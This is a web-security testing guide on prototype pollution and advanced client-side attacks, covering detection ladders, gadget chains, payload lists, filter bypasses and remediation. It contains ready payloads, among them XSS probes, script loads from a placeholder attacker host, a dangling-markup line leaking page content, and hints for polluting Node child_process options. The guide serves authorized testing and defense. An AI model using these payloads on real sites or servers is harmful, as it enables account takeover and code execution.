# 19 — Prototype Pollution and Advanced Client-Side Attacks

> **Level:** Intermediate → Research · **Impact:** DOM XSS → client-side RCE in Electron/Node → server-side RCE via Node gadgets → auth/logic bypass · **CWE-1321 / CWE-79 / CWE-94** · **OWASP A03/A08 adjacent**

---

## TL;DR

**Prototype pollution** is the JavaScript/DOM equivalent of "writing a property into every object": unsafe recursive merges or parsers let attacker input set `Object.prototype` (or a class prototype) properties such as `isAdmin`, `html`, `src`, or `shell`. Every object in the process then inherits that property. It comes in three flavors: **client-side** (browser JS — often via URL/hash/JSON/form parsers or `postMessage`; requires a **gadget** to turn polluted properties into XSS/script execution), **server-side** (Node.js — can reach RCE via `child_process` options, template engines, `require`/`import` gadgets), and **DOM clobbering** (HTML elements colliding with JS globals — a related client-side primitive). **Advanced client-side** also includes DOM XSS via dangerous sinks, `postMessage` flaws, CSP bypasses ([bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)), and dangling-markup/mXSS.

Minimal proof: pollute `Object.prototype.test7f3a=1` in a browser and show `({}).test7f3a === 1`; or trigger a gadget that makes a safe visible change / dialog on your own browser. Real impact: DOM XSS, account takeover via session actions, Node server RCE, Electron desktop app compromise. Fix: use safe merge/parse APIs, `Object.create(null)`, freeze `Object.prototype`/`Map`, schema-validate and reject `__proto__`/`constructor`/`prototype` keys, and avoid dangerous sinks (`innerHTML`/`eval` with polluted values).

---

## 1. First principles

### 1.1 JavaScript prototypes in one paragraph

Objects inherit properties from their prototype. `obj.__proto__` (or `Object.getPrototypeOf(obj)`) points to the prototype; normal objects eventually inherit from `Object.prototype`. If an attacker can assign to `Object.prototype.polluted`, then **every object** `{}` in that JS realm has `.polluted` (unless it has an own property). Reading `obj.polluted` returns attacker value; libraries and app code that read `options.polluted` without an own-property check will use attacker-controlled values.

```js
({}).polluted                 // undefined
Object.prototype.polluted = "yes"
({}).polluted                 // "yes"
```

The same applies to `Array.prototype`, `Function.prototype`, or specific class prototypes (`Object.assign(SomeClass.prototype, ...)` or via constructor walk).

### 1.2 How pollution happens

**Unsafe merge / deep extend / clone:**

```js
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object") {
      if (!target[key]) target[key] = {};
      merge(target[key], source[key]);      // key "__proto__" → target["__proto__"] is Object.prototype!
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'));
// ({}).isAdmin === true
```

**Unsafe path setters:** `set(obj, "a.b.c", value)` where path comes from user input (`a.__proto__.polluted`), or query parsers that expand dotted keys (`qs` old versions, `dot-prop`, `lodash.set` old versions, `merge-deep`, `deepmerge` unsafe configs).

**Client-side parsing:** URL query/hash parsed by a library into nested objects and merged into config/state; `JSON.parse` of `postMessage` data then merged; localStorage/sessionStorage JSON merged; form data with bracket notation (`__proto__[x]=y`) handled by a JS deserializer.

**Bypasses of key filters:** `constructor.prototype` (when `__proto__` is blocked), `prototype` alone in some patterns, nested arrays, `__proto__.x`, URL-encoded keys, Unicode escapes, `{"constructor":{"prototype":{"x":1}}}`.

**Server-side (Node):** same merge bugs in request body/query parsing, config merges, cache objects, `lodash`/`hoek`/`merge` older versions. Server-side pollution persists for the process lifetime (until restart) and affects all requests/users on that worker — a single request can poison other users' results.

### 1.3 From pollution to impact: gadgets

Pollution alone often doesn't execute code. Exploitation needs a **gadget**: code that reads a property from an object and uses it in a dangerous sink.

**Client-side gadget examples:**

```js
// Script src gadget
const s = document.createElement("script");
s.src = window.config.scriptUrl;          // polluted config.scriptUrl → attacker URL
document.head.appendChild(s);

// HTML/innerHTML gadget
container.innerHTML = options.html || ""; // polluted options.html → XSS (if sanitizer bypassed)

// jQuery gadgets
$(el).html(opts.html);                    // old jQuery html()
$(el)[opts.attr || "attr"](opts.key, opts.value);
$.extend(true, {}, userInput);            // pollution source

// Sanitizer/DOMPurify config gadgets (historical/version-specific)
DOMPurify.sanitize(dirty, {ALLOWED_ATTR: ... polluted ...});
```

**Server-side gadget examples (Node):**

```js
child_process.execSync("ls", options)     // polluted options.shell / options.env / options.argv0 / options.stdio
require("child_process").spawn(cmd, args, {shell: pollutedShell})
// template engines reading options from polluted props
// fetch/axios/http options polluted (headers, protocol) — SSRF/header injection in some versions
```

Gadgets change over versions; always reproduce against the exact library versions in a lab.

### 1.4 DOM-based XSS and other client-side primitives

**DOM XSS** occurs when client-side JS takes attacker-controlled data from a **source** and passes it to a dangerous **sink** without safe handling:

| Sources | Sinks (dangerous) |
|---|---|
| `location.search`, `location.hash`, `location.pathname`, `document.URL`, `document.referrer` | `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `Function`, `setTimeout(string)`, `setInterval(string)` |
| `window.name`, `postMessage` data, `localStorage`/`sessionStorage` | `element.src`, `href`, `action`, `formaction`, `iframe srcdoc`, `script.src`, `link.href` |
| `document.cookie`, `fetch`/XHR responses | `$(...).html()`, `.append()`, `.before()`, jQuery selectors (`$(location.hash)`), template engines (`Handlebars.compile` with untrusted template) |
| `URLSearchParams`, `FormData`, `history.state` | `location = ...` (open redirect/`javascript:`), `eval`, `new Function`, `WebAssembly` |

Some sinks are "safe-ish" only if the value is fully controlled/encoded (`textContent`, `setAttribute` with constant attr name, `createElement` with constant tag, `JSON.parse` without merge). Even `href`/`src` allow `javascript:`/`data:` if unvalidated.

**DOM clobbering:** HTML elements with `id`/`name` create global variables or shadow properties:

```html
<img name="config">
<form id="config"><input name="url" value="https://attacker/"></form>
<script> config.url // element/collection instead of app config → logic/XSS
</script>
```

If app JS does `if (window.config && config.scriptUrl)`, DOM clobbering can hijack `config` if sanitizer allows `id`/`name` attributes. This is why sanitizer allowlists must restrict `id`/`name` or code must use `let`/`const` and avoid globals.

**postMessage:** missing `origin` check on receiver + `event.data` used in sink; or sender uses `postMessage(data, "*")` leaking sensitive data to any opener/iframe. Also `MessageChannel`/`BroadcastChannel` origin assumptions.

**Other client-side issues:** mXSS (mutation XSS via innerHTML re-serialization), dangling markup (`<img src='//attacker/` stealing following HTML until quote), reverse tabnabbing (`window.opener`), CSS injection/exfil, service worker takeover (stale cache/XSS), `window.name` leaks, open redirect in JS, OAuth token leakage in fragments, WebSocket message injection, client-side template injection (Angular/Vue), JSONP hijacking.

---

## 2. Where it lives

| Surface | Client-side pollution source | Notes |
|---|---|---|
| URL query/hash parsed by app (`?__proto__[x]=y`, `#__proto__.x=y`) | Deparam/qs/query parser, custom merge | Check JS bundles for `qs`, `query-string`, `deparam`, `deepmerge`, `lodash` |
| `postMessage` data merged into state/config | `window.addEventListener("message", ...)` + `merge` | Also `event.data` used directly in DOM sink |
| JSON from API/localStorage merged into app state | Object.assign-like recursive merge | Stored pollution if persisted |
| Form data with bracket/dot notation | JS form-to-object libraries | `__proto__[polluted]=1` |
| Third-party widgets/analytics/tag managers | JSONP/script configs | Harder to test; look for script URL/anchor gadgets |
| jQuery `$.extend(true, ...)` | Classic pollution sink/source | Old jQuery versions (pre-3.4.0) had `__proto__` issues; app code still may misuse |
| Node server request parsing | `body-parser`/`qs`/custom merge, config merges, cache | Server-side, can lead to RCE or global logic bypass |
| DOM XSS | Any source → dangerous sink | See tables above; check inline scripts |
| DOM clobbering | HTML injection with `id`/`name` | Often a supporting primitive after sanitizer bypass |

---

## 3. Detection ladder

### Level 0 — Enumerate client-side JS and DOM sources

- Open devtools/Sources, list JS bundles, inline scripts, third-party scripts. Search for: `location`, `hash`, `search`, `URLSearchParams`, `document.URL`, `document.referrer`, `postMessage`, `addEventListener("message"`, `innerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `Function(`, `setTimeout(`, `$.extend`, `merge`, `deepmerge`, `lodash`, `qs`, `query-string`, `JSON.parse(localStorage`, `JSON.parse(sessionStorage`.
- Use **DOM Invader** (Burp browser) or browser devtools to inject canaries into URL/hash and see which reach sinks. Set canary (e.g., `pp7f3a`) in query/hash and search DOM/console.
- Map **sources** (where input enters) and **sinks** (where it could execute). Breakpoints in devtools help trace.

### Level 1 — Test for DOM XSS directly

For each source, inject benign markup canary and unique dialogs on your own browser:

```text
?q=dom7f3a<b>X</b>
#dom7f3a<img src=x onerror=console.log('dom7f3a')>
?next=javascript:console.log('dom7f3a')
```

Use devtools console or `alert`/`console.log` markers. Confirm the payload is actually parsed as HTML/JS (not text). Check the **exact context** at the sink (HTML, attribute, URL, JS string) and pick payloads accordingly ([03 XSS](03-xss.md), [payloads/xss.md](../payloads/xss.md)).

### Level 2 — Test for client-side prototype pollution

1. In devtools/console on the target page (your own browser), test whether pollution is possible via a source:

   ```js
   // Query: ?__proto__[pp7f3a]=polluted
   // Console check after loading:
   ({}).pp7f3a
   ({}).polluted
   ```

   Also try hash: `#__proto__[pp7f3a]=polluted`, `?constructor[prototype][pp7f3a]=polluted`, `?__proto__.pp7f3a=polluted`.
2. If source is `postMessage`, open devtools on the page and send from console/iframe: `window.postMessage(...)`; with a cross-origin iframe you control, send `{"__proto__":{"pp7f3a":"polluted"}}` and check `({}).pp7f3a` in the target frame (need same-origin console or reflected output to observe; DOM Invader can automate).
3. If pollution succeeds, test known **gadgets** systematically:
   - URL/hash -> pollution -> script src gadget (`scriptUrl`, `src`, `base`, `callback`, `onload`) — watch Network tab for request to `$COLLAB`.
   - HTML gadgets (`html`, `template`, `innerHTML`, `content`, `message`) — require sanitizer/config context; test with harmless markers then `console.log`.
   - jQuery gadgets (selector/attr/html/url; `$(el).html(...)`, `$("<script>")`), `$.globalEval`, `$.getScript`.
   - Framework gadgets (React `dangerouslySetInnerHTML` + state, Vue `v-html`, Angular bypassSecurityTrustHtml paths, Handlebars compile).
   - **DOM Invader** has built-in prototype pollution scanning and gadget detection; it can inject canaries via URL/hash/postMessage and scan for gadgets automatically. Use it in Burp's browser on authorized targets.

### Level 3 — Server-side prototype pollution (Node)

Detect with non-destructive probes in authorized environments:

- Send JSON with `{"__proto__":{"pp7f3a":"polluted"}}` or `{"constructor":{"prototype":{"pp7f3a":"polluted"}}}` to endpoints that merge input (profile update, settings, filters, search, import, config). Then observe behavior in subsequent requests:
  - A field/option you pollute reflects in responses across requests/users? Prefer neutral flags like `status: "pp7f3a"` or `excluded: true`; avoid privileged-looking keys such as `isAdmin` even on your own account unless the rules of engagement allow it.
  - Response differences: polluting a property read by app logic (e.g., `json spaces`, `status`, `role` on your own test account) changes behavior for subsequent requests.
  - Side-channel: pollute `status` (HTTP status code) or `json spaces` and see error responses change (known Node/Express probes from research). Use safe values that don't break service.
- **Black-box observable probes:** send pollution payload, then an invalid request/error and look for changed behavior; or use a property that appears in your own user's output only. Avoid changing global behavior for other users on production; use labs/own instances.
- If server-side pollution is found, look for **gadgets** (child_process options, template engine options, require/import) to escalate; use a lab matching the stack version.

### Level 4 — DOM clobbering and postMessage

- **DOM clobbering:** inject HTML with `id`/`name` where HTML injection/sanitizer allows; check whether globals/config objects get shadowed. In devtools: `window.someId`, `document.someId`, `typeof window.config`. Test anchors with `id` + `name`, nested `form`/`img` to create collections (`config.url`, `config[0]`). Look for global config objects referenced without `let/const` or `window.config`.
- **postMessage:** find message listeners via devtools/source; test missing origin validation by sending messages from a different-origin page you control (or devtools with a different origin iframe). Check whether `event.data` reaches sinks or config merges. Check sender side for `postMessage(secret, "*")` leaks.
- **mXSS/dangling markup:** test sanitizer behavior with mutation payloads (`<math><mtext>...`, SVG/MathML integration points, `<noscript>`, comments) in labs; check where sanitized HTML is later inserted.

---

## 4. Exploitation ladder

### 4.1 Client-side pollution → DOM XSS

1. Confirm pollution with `({}).pp7f3a` in page context.
2. Find a gadget that reads a polluted property into a sink. Example gadget chain (lab):

   ```js
   // App code:
   const cfg = merge({}, JSON.parse(decodeURIComponent(location.hash.slice(1))));  // source
   // somewhere:
   const s = document.createElement("script");
   s.src = cfg.analyticsUrl || "https://cdn.example/analytics.js"; // gadget reads cfg.analyticsUrl
   document.head.appendChild(s);
   ```

   Payload in hash:

   ```text
   #__proto__[analyticsUrl]=https://$ATTACKER/x.js
   ```

   Then `cfg.analyticsUrl` resolves through `Object.prototype.analyticsUrl` → script loads attacker JS. In real apps, a more common chain is:

   - `location.hash` parsed as query → pollution of properties read by a UI library.
   - Known gadgets exist in specific versions of libraries (e.g., old `jquery`, `bootstrap`, `vue`, `angular`, `select2`, `moment`); identify the exact version, research known gadgets, and verify in a lab.
3. Demonstrate with benign callback (script load to `$COLLAB` or `console.log('pp7f3a')`) and then, if authorized, `alert(document.domain)`/same-origin action. Minimal proof is enough.

### 4.2 Using DOM Invader (Burp browser)

- Enable **DOM Invader** extension in Burp's built-in browser.
- Configure canary (e.g., `pp7f3a`), enable **Prototype pollution** and **DOM XSS** scanning; browse the target.
- DOM Invader injects canaries into query/hash and reports sources, sinks, and pollution findings. Use it to locate candidates, then confirm manually and build the chain. It also helps with `postMessage` testing.

### 4.3 Server-side prototype pollution → impact

In a lab/own instance:

1. Find an endpoint that merges JSON (e.g., settings update, search filters, import). Send `{"__proto__":{"polluted":"pp7f3a"}}` and then request an endpoint whose response includes inherited properties or behavior. For example, in Node/Express apps a polluted option could alter JSON output/status or a library option.
2. **Logic bypass:** pollute properties like `isAdmin`, `role`, `verified`, `allowed`, `plan` (if app logic reads `user.isAdmin` and user object lacks own `isAdmin`, it inherits `true`). This is highly app-specific; test on your own test account in a lab/authorized scope.
3. **RCE via gadgets (authorized lab):** known Node gadget classes:
   - `child_process` options: `shell`, `argv0`, `env`, `NODE_OPTIONS` (via env) — if app calls `spawn`/`execFile`/`fork` with an options object that reads polluted props (without own-property guard), polluting `shell` or `NODE_OPTIONS` may execute code.
   - `require`/module loading options, template engines (EJS `outputFunctionName`, Pug `pretty`/`compileDebug`, Handlebars `allowProto*`, etc. — version-specific), `import()` options.
   - `fetch`/HTTP clients: polluted `headers`/`method`/`redirect` could cause SSRF/header issues.
4. Always verify against exact package versions in a lab. Server-side pollution can be **global and persistent** — one request affects all users on that worker, so avoid testing destructive/RCE gadgets on production; stop at benign proof/impact assessment and report.

### 4.4 DOM clobbering chains

- Suppose an app uses a global `config` object for script URLs or auth flags, and HTML injection is possible (e.g., via markdown/HTML profile that allows `id`/`name`). Inject:

  ```html
  <a id="config"></a>
  <form id="config"><input name="scriptUrl" value="https://$ATTACKER/x.js"></form>
  ```

  Later `config.scriptUrl` might resolve to the input value instead of app config → script loads attacker JS. Or clobber `window.defaultConfig`/`document.currentScript` etc.
- Common useful names: `config`, `defaultConfig`, `settings`, `options`, `user`, `token`, `csrf`, `api`, `baseUrl`, `scriptUrl`, `callback`.
- Use sanitizer bypass contexts (allowlist that permits `id`/`name` without prefix restrictions) — DOMPurify historically added clobbering protections (`SANITIZE_DOM`, `SANITIZE_NAMED_PROPS`) and disallows `id`/`name` by default in newer versions; version matters.

### 4.5 postMessage exploitation

- Receiver page has:
  ```js
  window.addEventListener("message", (e) => {
    // missing e.origin check
    document.getElementById("content").innerHTML = e.data.html; // sink
  });
  ```
  From an attacker page/iframe (`$ATTACKER`), `targetWindow.postMessage({html:"<img src=x onerror=...>"}, "*")` → XSS on target origin.
- Or receiver merges `e.data` into config → prototype pollution (above).
- Sender leaks: target calls `opener.postMessage({token: "..."} , "*")` or `iframe.contentWindow.postMessage(userData, "*")` — attacker who opened it / embeds it receives data. Check `targetOrigin` values and whether sensitive data is sent.
- Confirm in lab with an iframe/page you control; same-origin postMessage tests in devtools only prove sink, not cross-origin exploitability.

### 4.6 Other client-side exploitation

- **Dangling markup:** inject unclosed attribute/tag to exfiltrate subsequent HTML (including CSRF tokens, sensitive forms) to attacker: `<img src='//$COLLAB/leak?` — the browser sends everything until the next `'` as part of the URL. Impact depends on where injection sits relative to secrets and CSP. Test in labs.
- **mXSS:** sanitizer allows HTML that mutates into executable markup after innerHTML serialization/deserialization (namespace confusion, `<noscript>`, MathML/SVG). Use known sanitizer bypass payloads for the exact version (DOMPurify version history); verify in browser.
- **CSP bypass:** see [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md) for JSONP endpoints, angular libraries, nonce reuse, base-uri injection, etc. Cache poisoning can turn reflected XSS into stored ([17](17-cache-poisoning-deception.md)).
- **Client-side template injection (CSTI):** Angular/Vue expressions in user-controlled template strings (`{{constructor.constructor('alert(1)')()}}` etc., framework-version-specific) execute in browser; separate from server-side SSTI ([10](10-ssti.md)).
- **Service worker abuse:** if attacker can upload a SW at scope root via XSS/upload/path confusion, it can intercept all requests for the origin → persistent XSS/credential theft. Requires same-origin script hosting and proper headers (Service-Worker-Allowed, scope).
- **Reverse tabnabbing:** `target="_blank"` without `rel=noopener` lets attacker page control `window.opener` (phishing/redirect); lower severity but chains with link injection.
- **window.name / DOM storage:** attacker sets `window.name` via link then target reads it unsafely; `localStorage` pollution persists across sessions (stored client-side issue).

---

## 5. Payloads and contexts

### 5.1 Client-side pollution probes (URL/hash)

```text
?__proto__[pp7f3a]=polluted
?__proto__.pp7f3a=polluted
?constructor[prototype][pp7f3a]=polluted
#__proto__[pp7f3a]=polluted
#__proto__.pp7f3a=polluted
?__proto__[polluted]=1&__proto__[isAdmin]=true
```

Bracket/dot notation support depends on parser (`qs` supports brackets/nesting; custom code may use dot paths).

### 5.2 postMessage pollution / XSS probes (from console or attacker iframe)

```js
// Pollution via postMessage
target.postMessage(JSON.parse('{"__proto__":{"pp7f3a":"polluted"}}'), "*");
target.postMessage({__proto__: {pp7f3a: "polluted"}}, "*");

// DOM XSS via postMessage sink
target.postMessage({html: "<img src=x onerror=console.log('pp7f3a')>"}, "*");
target.postMessage("<img src=x onerror=console.log('pp7f3a')>", "*");
```

### 5.3 JSON pollution payloads (server/client merge)

```json
{"__proto__":{"pp7f3a":"polluted"}}
{"constructor":{"prototype":{"pp7f3a":"polluted"}}}
{"a":{"__proto__":{"pp7f3a":"polluted"}}}
{"__proto__.pp7f3a":"polluted"}
```

### 5.4 DOM XSS context probes

```html
dom7f3a<b>X</b>
dom7f3a"><img src=x onerror=console.log('dom7f3a')>
'><svg onload=console.log('dom7f3a')>
javascript:console.log('dom7f3a')
<img src=x onerror=console.log('dom7f3a')>
```

Use the context from [vulns/03-xss.md](03-xss.md); the source may be `location.hash`, `location.search`, `postMessage`, `window.name`, `document.referrer`, or storage. Some sinks decode/encode (e.g., `decodeURIComponent`), so try double-encoded payloads.

### 5.5 DOM clobbering examples

```html
<a id="config"></a>
<a id="config" name="config"></a>
<form id="config"><input name="scriptUrl" value="https://$ATTACKER/x.js"></form>
<img name="config">
<form id="config"><input name="html" value="<img src=x onerror=alert(1)>"></form>
```

### 5.6 jQuery gadgets (historical/version-dependent)

```js
// Classic gadget patterns in app code using user-polluted options:
$(el).html(opts.html)
$(opts.selector)                           // if opts.selector polluted with HTML/script
$(el)[opts.attr](opts.key, opts.value)
$.extend(true, {}, JSON.parse(userInput))  // source (old jQuery versions)
```

### 5.7 Server-side gadget starting points (lab/own instance only)

```js
// If app calls child_process with an options object that inherits from polluted prototype:
// pollute {"__proto__":{"shell":"/bin/sh","argv0":"..."}} or env/NODE_OPTIONS depending on call shape
// template engines: pollute options read at compile/render time (version-specific)
```

Do not test RCE gadgets on production; reproduce in a local Node app with the same dependency versions and then assess whether the target's call shapes match.

---

## 6. Bypass / filter matrix

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| Blocks `__proto__` key | Direct pollution | `constructor.prototype` path; nested/encoded keys | `{"constructor":{"prototype":{"x":1}}}` |
| Blocks `constructor` + `__proto__` | String filters | URL-encoded/Unicode keys, array/object variants, dot paths, parser-specific keys (`prototype`), JSON unicode escapes | `\u005f\u005fproto\u005f\u005f` |
| `Object.freeze(Object.prototype)` | Pollution via assignment | Bootstrapping timing (if app freezes late), alternative prototypes (`Array.prototype`, class prototypes), gadgets not relying on pollution | Check freeze timing; test other prototypes |
| `Object.create(null)` / `Map` | Prototype inheritance | Only works if app actually uses null-proto objects everywhere; find objects still regular | Audit merge targets |
| `hasOwnProperty` checks | Inherited gadget props | Gaps in some code paths/libraries; find a gadget without check | Fuzz options |
| JSON schema/DTO validation | Unknown keys | Prototype keys may pass schema validation or be accepted by permissive libraries; nested objects; content-type parsers | Test each parser |
| WAF keyword filters (`__proto__`) | Obvious payloads | Encoding in JSON/URL, nested keys, alternate content types, split keys via parameters | `%5f%5fproto%5f%5f` |
| Sanitizer strips `id`/`name` | DOM clobbering | Version-specific sanitizer bypass; allowed elements/attrs (`name` on `<form>`/`<img>`, `id` allowlists); mXSS | DOMPurify historical clobbering payloads (check version) |
| CSP blocks inline script | DOM XSS execution | CSP bypass via allowed script sources/JSONP/angular/nonce reuse; see CSP bypass page | [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md) |
| `postMessage` origin check | Cross-origin messages | Origin parsing bugs (e.g., `startsWith`, `indexOf`, regex unanchored), `null` origin, sandboxed iframe, `document.domain`, redirects | `e.origin.indexOf("trusted.com")` bypass with `trusted.com.$ATTACKER`? (only if regex/logic flawed) |
| `targetOrigin: "*"` on sender | Data leaks | Design flaw; check sensitive messages | Intercept with attacker opener/iframe |
| Trusted Types | innerHTML sink injection | Policy bypasses/unsafe policy usage, non-DOM sinks, JSONP/script gadgets, dependency gadgets | See CSP/Trusted Types research |
| Sink uses `textContent` | HTML injection | Logic/gadget changes, clobbering, other sinks | Find alternate sink |

---

## 7. Edge cases and research notes

- **Framework reactivity:** React/Vue re-render values through text nodes by default; `dangerouslySetInnerHTML`/`v-html` are explicit risky sinks. Pollution of React props/state can still cause gadget chains in libraries. Angular sanitizes but `bypassSecurityTrust*` and template compilation have CSTI risks.
- **Client-side pollution is per-page/origin realm:** pollution in one iframe does not affect another origin. Same-origin iframes and popups each have their own JS realm, so each must be polluted separately, but they share storage and can communicate via `postMessage`. Service workers have their own realm; pollution there does not directly pollute page realms. Server-side Node.js pollution is process-wide (see below).
- **Persistent/stored client-side pollution:** if polluted object is saved to `localStorage`/IndexedDB and re-merged on future visits, XSS becomes persistent for that browser; app-level stored config/DOM clobbering via HTML injection persists server-side.
- **Server-side pollution:** polluted prototype affects **all requests handled by that Node process** until restart/cleanup; can break app, bypass checks, or alter library behavior (template `escapeFunction`, EJS `outputFunctionName`, Pug `pretty`/`compileDebug`, Handlebars `allowProto*`, `child_process` options, `require` options). Exploit only in labs/own instances; scope carefully.
- **DOM clobbering subtleties:** an element with `id`/`name` becomes a named property on `window`, but a script's `let`/`const` declaration with the same name takes precedence for bare identifiers, so `window.name` and the bare identifier can resolve differently. Anchors with `id`+`name` and forms with named controls also create properties; multiple clobber elements produce collections (`HTMLCollection`). Check browser behavior in the target (Chromium/Firefox/Safari differ in edge cases).
- **mXSS:** sanitizer + later innerHTML round-trip mutates markup (e.g., `<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">` style historical bypasses). Version-specific; use DOMPurify's changelog/research and test in lab.
- **Dangling markup & CSP:** exfiltration to the attacker via URL requires `img-src`/CSP allowance or a navigation; if CSP blocks the image request, alternate channels (`form-action`, `preconnect`, top-level navigation) depend on their own directives, so validate in a lab.
- **postMessage `targetOrigin`:** sender using `"*"` with sensitive data, or receiver missing origin check; also `MessagePort` transferable and `BroadcastChannel` (same-origin) assumptions.
- **DOM XSS via `location` in single-page apps:** routing libraries may sanitize differently; `javascript:` in `href`/`location` contexts needs user interaction or automatic navigation; check browser behavior.
- **Electron/desktop:** client-side pollution/RCE can become OS command execution if Node integration enabled; out of typical web scope but worth noting for desktop apps built on web stacks.
- **Browser extensions:** content scripts sharing DOM can be affected by page DOM clobbering; not typical web target, mention only if in scope.

---

## 8. Chains

| Primitive | Next link | Impact |
|---|---|---|
| Client-side pollution + script-src gadget | Load attacker JS | DOM XSS → session/CSRF actions → ATO ([chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md)) |
| DOM XSS | Read CSRF token/nonce, call API | Account takeover/admin actions |
| Server-side pollution + auth logic gadget | `isAdmin`/role inherited | Privilege escalation ([chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md)) |
| Server-side pollution + child_process/template gadget | RCE | Host compromise |
| DOM clobbering | Hijack config/script URL/auth flags | XSS, logic bypass |
| postMessage missing origin | DOM XSS / pollution | Same as above |
| Dangling markup / mXSS | Exfiltrate CSRF tokens/session data | ATO, CSRF bypass |
| Polluted config + CSP bypass | Execute script under strict CSP | XSS when CSP otherwise blocks ([bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)) |

Related: [03 XSS](03-xss.md), [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md), [12 Deserialization](12-deserialization.md), [17 Cache poisoning](17-cache-poisoning-deception.md).

---

## 9. Real-world patterns

1. **Client-side pollution via URL/hash** is reported mostly in apps using query parsers/merge libraries with hash routing or analytics/tag managers. Real impact requires gadgets; DOMPurify/jQuery/Bootstrap/Angular/Vue gadget research has produced many XSS chains, though many frameworks have since hardened.
2. **jQuery `$.extend(true, ...)`** with user-controlled JSON/query was a classic source; apps that merge settings objects from URL/`postMessage` remain vulnerable even on modern jQuery.
3. **Server-side prototype pollution** became a well-known Node.js bug class via research (e.g., Olivier Arteau's "Prototype pollution attack in NodeJS application", 2018; PortSwigger Research "Server-side prototype pollution" 2022). It often starts with a JSON merge endpoint and escalates through child_process/template-engine gadgets to RCE.
4. **DOM XSS** is still the most common client-side bug: single-page apps take `location.hash`/`search`, `postMessage`, or API data and pass to `innerHTML`/`eval`/jQuery. DOM Invader/DevTools make discovery systematic.
5. **postMessage flaws** are frequent in embedded widgets, iframes, and OAuth popups: missing origin checks on receiver, or `postMessage(..., "*")` leaking tokens. Easy to confirm in labs with two origins you control.
6. **DOM clobbering** resurfaces when apps rely on globals or IDs and HTML injection exists; sanitizers have improved but misconfigurations (`ADD_ATTR: ['id','name']`, `ALLOW_UNKNOWN_PROTOCOLS`, old versions) can re-enable it.
7. **Trusted Types/CSP** raise the bar but don't eliminate DOM XSS if the app has unsafe policies, JSONP/script gadgets, or server-side pollution in gadget chains. Modern bug bounty targets often focus on these edge cases.
8. **mXSS** continues to evolve around DOMPurify/sanitizer-versions and browser parsing changes; keep libraries updated and test in real browsers.

---

## 10. Tooling

- **Burp Suite browser + DOM Invader** — DOM XSS sources/sinks, prototype pollution scanning (URL/hash/`postMessage`), gadget detection, canary configuration.
- **Browser devtools** — Sources (search all JS), breakpoints on sinks, Console checks (`({}).prop`, `Object.getOwnPropertyNames(Object.prototype)`), Network tab for script loads, Elements/DOM breakpoints.
- **DOMPurify demos / sanitizer bypass resources** (PayloadsAllTheThings, research blogs), version-specific.
- **Prototype pollution tools:** `ppfuzz` (client-side detection), PortSwigger's **Server-Side Prototype Pollution** scanner/Burp extension (`server-side-prototype-pollution`), `ppmap` scanner (verify maintenance/safety; noisy), and `prototype-pollution-nsec18` research/tools.
- **Node local labs:** build small Express apps with known vulnerable versions (`merge`, `lodash`, `qs`, EJS/Pug/Handlebars) to reproduce server-side pollution and gadgets; use `npm audit`/Snyk to find versions.
- **GraphQL/JS analysis:** prettifiers (`prettier`, `js-beautify`), source maps, `waybackurls`/JS history for old bundles.
- **CSP:** Google CSP Evaluator, [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md); browser console reports.
- **Testing postMessage:** custom attacker HTML page hosted on a different origin/port you control; devtools `window.postMessage`.

---

## 11. Remediation

### Prototype pollution

1. **Avoid recursive merge from untrusted input.** Use safe libraries with prototype-pollution protections and keep them updated (`lodash` ≥ 4.17.21, `qs` patched versions, `deepmerge` safe usage, `Object.assign` only for own enumerable keys into safe targets — still check key names).
2. **Reject dangerous keys** at parse/merge boundaries: `__proto__`, `constructor`, `prototype` (for nested/dotted paths too, after decoding/normalization). Use a null-prototype object (`Object.create(null)`) or `Map` for dictionaries/config maps populated from user input.
3. **Prefer `Map`/`Set` over plain objects for dynamic keys.** Use `Object.hasOwn`/`hasOwnProperty` checks before reading options/merged properties; avoid option spread into dangerous library calls (`child_process`, template compile, etc.) unless validated.
4. **Freeze prototypes** where feasible (`Object.freeze(Object.prototype)`, `Object.freeze(Array.prototype)`) as defense-in-depth; test compatibility. Note: not a substitute for safe merging.
5. **Schema validation and allowlists** for request JSON/query/body: only expected fields/types, no arbitrary nested merges. `additionalProperties: false`.
6. **Server-side hardening:** never pass user-controlled objects directly as options to `child_process`, template engines, `require`, or HTTP clients; construct options explicitly with own properties. Keep Node and dependencies patched; monitor for prototype pollution advisories.
7. **Client-side:** validate/parse URL/hash/`postMessage` data strictly; avoid merging untrusted objects into config/state; use `postMessage` with explicit origin checks and `targetOrigin` (never `"*"` for sensitive data); sanitize HTML with a current DOMPurify/Trusted Types setup and restrict `id`/`name` where clobbering matters.

### DOM XSS / advanced client-side

- **Use safe DOM APIs:** `textContent`, `createElement` with constant tag, `setAttribute` with validated values, `URL` parsing with scheme/host checks. Avoid `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, string timers, jQuery `.html()`/`.append()` with untrusted data.
- **Contextual output encoding + sanitization** with a maintained library (DOMPurify) for rich HTML; enable Trusted Types + strict CSP ([bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md)), `require-trusted-types-for 'script'`, `trusted-types` policy.
- **Framework hardening:** avoid `dangerouslySetInnerHTML`/`v-html`/`bypassSecurityTrustHtml`; keep frameworks updated; avoid client-side template compilation of untrusted strings.
- **postMessage:** always verify `event.origin` against an exact allowlist (parse origin; avoid `startsWith`/`indexOf`/regex loopholes), verify `event.source` when relevant, validate message schema; send with explicit `targetOrigin`.
- **DOM clobbering:** don't rely on global variables/IDs; declare locals with `let/const`; use `document.getElementById`/`querySelector` with namespaced IDs; sanitizer config to disallow `id`/`name` on untrusted HTML or prefix them; DOMPurify clobbering protections enabled/updated.
